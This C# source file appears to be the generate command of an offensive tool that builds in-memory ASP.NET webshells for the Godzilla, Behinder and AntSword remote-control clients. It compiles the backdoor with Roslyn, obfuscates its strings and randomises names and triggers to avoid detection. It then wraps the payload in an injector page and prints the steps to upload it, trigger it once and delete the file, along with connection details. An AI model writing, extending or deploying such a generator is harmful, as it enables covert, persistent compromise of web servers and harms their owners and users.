namespace NMG;

public class GenerateOptions
{
    public string ShellType { get; set; } = "vpp";
    public string ShellProtocol { get; set; } = "godzilla";
    public string Password { get; set; } = "";
    public string? Key { get; set; }
    public string? VirtualPath { get; set; }
    public string? Header { get; set; }
    public string? HeaderName { get; set; }
    public string TargetFramework { get; set; } = "net40";
    public string OutputFormat { get; set; } = "aspx";
    public int? Seed { get; set; }
    public string? OutputFile { get; set; }
}

public static class GenerateCommand
{
    public static int Run(string[] args)
    {
        var opts = new GenerateOptions();
        for (int i = 0; i < args.Length; i++)
        {
            switch (args[i].ToLowerInvariant())
            {
                case "--type": opts.ShellType = NextArg(args, ref i, "--type"); break;
                case "--shell": opts.ShellProtocol = NextArg(args, ref i, "--shell"); break;
                case "--pass": opts.Password = NextArg(args, ref i, "--pass"); break;
                case "--key": opts.Key = NextArg(args, ref i, "--key"); break;
                case "--path": opts.VirtualPath = NextArg(args, ref i, "--path"); break;
                case "--header": opts.Header = NextArg(args, ref i, "--header"); break;
                case "--headername": opts.HeaderName = NextArg(args, ref i, "--headername"); break;
                case "--target": opts.TargetFramework = NextArg(args, ref i, "--target"); break;
                case "--format": opts.OutputFormat = NextArg(args, ref i, "--format"); break;
                case "--seed": opts.Seed = int.Parse(NextArg(args, ref i, "--seed")); break;
                case "-o": opts.OutputFile = NextArg(args, ref i, "-o"); break;
                default: Console.Error.WriteLine($"Unknown option: {args[i]}"); return 1;
            }
        }
        if (string.IsNullOrEmpty(opts.Password)) { Console.Error.WriteLine("Error: --pass is required"); return 1; }
        var validTypes = new[] { "vpp", "route", "httplistener", "eventsub" };
        if (!validTypes.Contains(opts.ShellType)) { Console.Error.WriteLine($"Error: --type '{opts.ShellType}' not supported. Valid: {string.Join(", ", validTypes)}"); return 1; }
        var validProtocols = new[] { "godzilla", "behinder", "antsword" };
        if (opts.ShellType == "httplistener" && opts.ShellProtocol != "godzilla")
        {
            Console.Error.WriteLine("Error: httplistener currently only supports godzilla protocol.");
            return 1;
        }
        if (!validProtocols.Contains(opts.ShellProtocol)) { Console.Error.WriteLine($"Error: --shell '{opts.ShellProtocol}' not supported. Valid: {string.Join(", ", validProtocols)}"); return 1; }
        if (opts.ShellProtocol == "behinder" && opts.ShellType != "vpp" && opts.ShellType != "route")
        {
            Console.Error.WriteLine("Error: behinder protocol supports --type vpp (virtual page) or route; other types are not implemented for behinder.");
            return 1;
        }

        string key = opts.Key ?? DeriveKey(opts.Password, opts.ShellProtocol);
        var rng = new Randomizer.SeedRandom(opts.Seed);
        string ns = rng.NextNamespace();
        string cls = rng.NextClassName();
        string virtualPath = opts.VirtualPath ?? rng.NextVirtualPath();
        string triggerName = opts.HeaderName ?? rng.NextHexString(8);

        // Behinder aspx protocol key is UTF8(md5(password)[0:16]); it is independent of
        // the --key option, which only applies to the Godzilla protocol.
        if (opts.ShellProtocol == "behinder")
        {
            key = BehinderKey(opts.Password);
        }

        Console.WriteLine($"[+] namespace: {ns}");
        Console.WriteLine($"[+] class:     {cls}");
        Console.WriteLine($"[+] path:      {virtualPath}");
        Console.WriteLine($"[+] key:       {key}");
        Console.WriteLine($"[+] trigger:  {triggerName}");

        string source = RenderTemplate(opts, ns, cls, key, virtualPath, triggerName);
        Console.WriteLine("[+] template rendered");

        var asmName = cls.ToLower();
        var compiler = new Compiler.RoslynCompiler();
        var (success, dllBytes, diags) = compiler.Compile(source, opts.TargetFramework, asmName);
        if (!success)
        {
            Console.Error.WriteLine("[!] Compilation failed:");
            foreach (var d in diags) Console.Error.WriteLine($"    {d}");
            return 1;
        }
        Console.WriteLine($"[+] compiled:  {dllBytes.Length} bytes ({opts.TargetFramework})");
        Console.WriteLine($"[+] assembly:  {asmName}.dll ({opts.ShellProtocol} protocol)");
        if (opts.Seed.HasValue) Console.WriteLine($"[+] seed:      {opts.Seed.Value} (deterministic)");
        Console.WriteLine($"[+] security:  trigger randomized, strings obfuscated");

        string? output = null;
        switch (opts.OutputFormat.ToLowerInvariant())
        {
            case "aspx": output = Formats.AspxInjector.Wrap(dllBytes, ns, cls); break;
            case "b64": output = Formats.Base64Output.Wrap(dllBytes); break;
            case "dll":
                if (string.IsNullOrEmpty(opts.OutputFile)) { Console.Error.WriteLine("Error: --format dll requires -o"); return 1; }
                File.WriteAllBytes(opts.OutputFile, dllBytes);
                break;
            default: Console.Error.WriteLine($"Error: unknown format '{opts.OutputFormat}'"); return 1;
        }
        if (output != null)
        {
            if (string.IsNullOrEmpty(opts.OutputFile)) Console.WriteLine(output);
            else File.WriteAllText(opts.OutputFile, output);
        }

        string sha256 = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(dllBytes)).ToLower();
        Console.WriteLine($"[+] sha256:   {sha256}");
        if (opts.OutputFile != null)
            Console.WriteLine($"[+] payload: {Path.GetFullPath(opts.OutputFile)}  (type={opts.ShellType}, shell={opts.ShellProtocol}, target={opts.TargetFramework})");
        Console.WriteLine("[+] upload and access once to trigger injection, then delete the file");
        PrintConnectionInfo(opts, key, virtualPath);
        return 0;
    }

    static void PrintConnectionInfo(GenerateOptions opts, string key, string virtualPath)
    {
        Console.WriteLine($"[+] {opts.ShellProtocol} connection:");
        if (opts.ShellProtocol == "behinder")
        {
            string basePath = "/" + virtualPath.Replace("\\", "/").Trim('/');
            Console.WriteLine($"    URL:    http://<target>{basePath}/{(opts.ShellType == "route" ? "x.aspx" : "shell.aspx")}");
            Console.WriteLine($"    Pass:   {opts.Password}");
            Console.WriteLine($"    Key:    UTF8(md5(pass)[0:16]) = {key}");
            if (opts.ShellType == "route")
            {
                Console.WriteLine($"    Prot:   Behinder 4.x; --type route (IHttpHandler, no compile cache)");
                Console.WriteLine($"    Enc:    legacy AES-CBC (GUI default) + Base64/AES-ECB (id=28)");
            }
            else
            {
                Console.WriteLine($"    Prot:   Behinder 4.x; --type vpp (virtual page)");
                Console.WriteLine($"    Enc:    legacy AES-CBC (GUI default) + Base64/AES-ECB (id=28)");
            }
            return;
        }
        Console.WriteLine($"    URL:    http://<target>/any-existing-page");
        Console.WriteLine($"    Pass:   {opts.Password}");
        if (opts.ShellProtocol == "godzilla")
        {
            Console.WriteLine($"    Key:    {key}");
            Console.WriteLine($"    Enc:    AES-128");
            Console.WriteLine($"    Type:   C#");
        }
        else if (opts.ShellProtocol == "antsword")
        {
            Console.WriteLine($"    Enc:    Base64");
            Console.WriteLine($"    Type:   PHP/ASP/JSP/.NET Custom");
        }
    }

    static string NextArg(string[] args, ref int index, string name)
    {
        index++;
        if (index >= args.Length) { Console.Error.WriteLine($"Error: {name} requires a value"); Environment.Exit(1); }
        return args[index];
    }

    static string DeriveKey(string password, string protocol)
    {
        using var md5 = System.Security.Cryptography.MD5.Create();
        byte[] hash = md5.ComputeHash(System.Text.Encoding.UTF8.GetBytes(password));
        return BitConverter.ToString(hash).Replace("-", "").ToLowerInvariant()[..16];
    }

    static string BehinderKey(string password)
    {
        // Behinder aspx protocol uses UTF8(md5(password)[0:16]) as the AES-128 key.
        return DeriveKey(password, "behinder");
    }

    static string RenderTemplate(GenerateOptions opts, string ns, string cls, string key, string virtualPath, string triggerName)
    {
        string quotedPass = "\"" + opts.Password.Replace("\\", "\\\\").Replace("\"", "\\\"") + "\"";
        string quotedTrigger = "\"" + triggerName.Replace("\"", "\\\"") + "\"";
        string quotedKey = "\"" + key.Replace("\"", "\\\"") + "\"";

        // Behinder shells need a host that exposes Encrypt/Decrypt (the payload reflects
        // them). Two shapes: vpp serves a virtual aspx page (ASP.NET compiles it, leaving
        // cache files) and route serves an IHttpHandler (nothing to compile).
        if (opts.ShellProtocol == "behinder")
        {
            return RenderBehinder(opts, ns, cls, key, virtualPath);
        }

        string members, trigger, randomStr;

        if (opts.ShellProtocol == "godzilla")
        {
            byte xorKey = (byte)((opts.Seed ?? 42) % 256);
            members = Shells.GodzillaCSharp.MembersBlock
                .Replace("{{PASSWORD_ENC}}", Randomizer.StringObfuscator.Encode(opts.Password, xorKey))
                .Replace("{{KEY_ENC}}", Randomizer.StringObfuscator.Encode(key, xorKey))
                .Replace("{{XOR_KEY}}", "0x" + xorKey.ToString("X2"));
            trigger = Shells.GodzillaCSharp.TriggerBlock.Replace("{{PASSWORD}}", quotedTrigger).Replace("{{KEY}}", quotedKey);
            randomStr = Shells.GodzillaCSharp.RandomStringBlock;
        }
        else
        {
            members = Shells.AntSwordNet.MembersBlock.Replace("{{PASSWORD}}", quotedPass);
            trigger = Shells.AntSwordNet.TriggerBlock.Replace("{{PASSWORD}}", quotedPass);
            randomStr = Shells.AntSwordNet.RandomStringBlock;
        }

        string template = opts.ShellType switch
        {
            "vpp" => Templates.VppTemplate.Source,
            "route" => Templates.RouteTemplate.Source,
            "httplistener" => Templates.HttpListenerTemplate.Source,
            "eventsub" => Templates.EventSubscriptionTemplate.Source,
                        _ => throw new NotSupportedException(opts.ShellType)
        };

        return template
            .Replace("{{NAMESPACE}}", ns)
            .Replace("{{CLASSNAME}}", cls)
            .Replace("{{MEMBERS}}", members)
            .Replace("{{TRIGGER_BLOCK}}", trigger)
            .Replace("{{RANDOM_STRING}}", randomStr)
            .Replace("{{LISTENER_URL}}", opts.Header ?? "http://*:80/godzilla/");
    }

    static string RenderBehinder(GenerateOptions opts, string ns, string cls, string key, string virtualPath)
    {
        string quotedPass = "\"" + opts.Password.Replace("\\", "\\\\").Replace("\"", "\\\"") + "\"";
        string quotedKey = "\"" + key.Replace("\"", "\\\"") + "\"";
        string appRelative = "/" + virtualPath.Replace("\\", "/").Trim('/');

        if (opts.ShellType == "route")
        {
            return Templates.BehinderRouteTemplate.Source
                .Replace("{{NAMESPACE}}", ns)
                .Replace("{{CLASSNAME}}", cls)
                .Replace("{{PASSWORD}}", quotedPass)
                .Replace("{{KEY}}", quotedKey)
                .Replace("{{MARKER}}", "\"" + appRelative.ToLowerInvariant().Replace("\"", "\\\"") + "\"");
        }

        // The page source is embedded as Base64 so the outer aspx parser of the injector
        // never sees <%@ directives or <% blocks from the inner page.
        string page = Templates.BehinderPageTemplate.PageSource.Replace("{{KEY}}", quotedKey);
        string pageB64 = "\"" + Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(page)) + "\"";

        return Templates.BehinderPageTemplate.RegistrarSource
            .Replace("{{NAMESPACE}}", ns)
            .Replace("{{CLASSNAME}}", cls)
            .Replace("{{PASSWORD}}", quotedPass)
            .Replace("{{KEY}}", quotedKey)
            .Replace("{{VIRTUAL_PATH}}", "\"" + appRelative.Replace("\"", "\\\"") + "\"")
            .Replace("{{PAGE_B64}}", pageB64);
    }
}
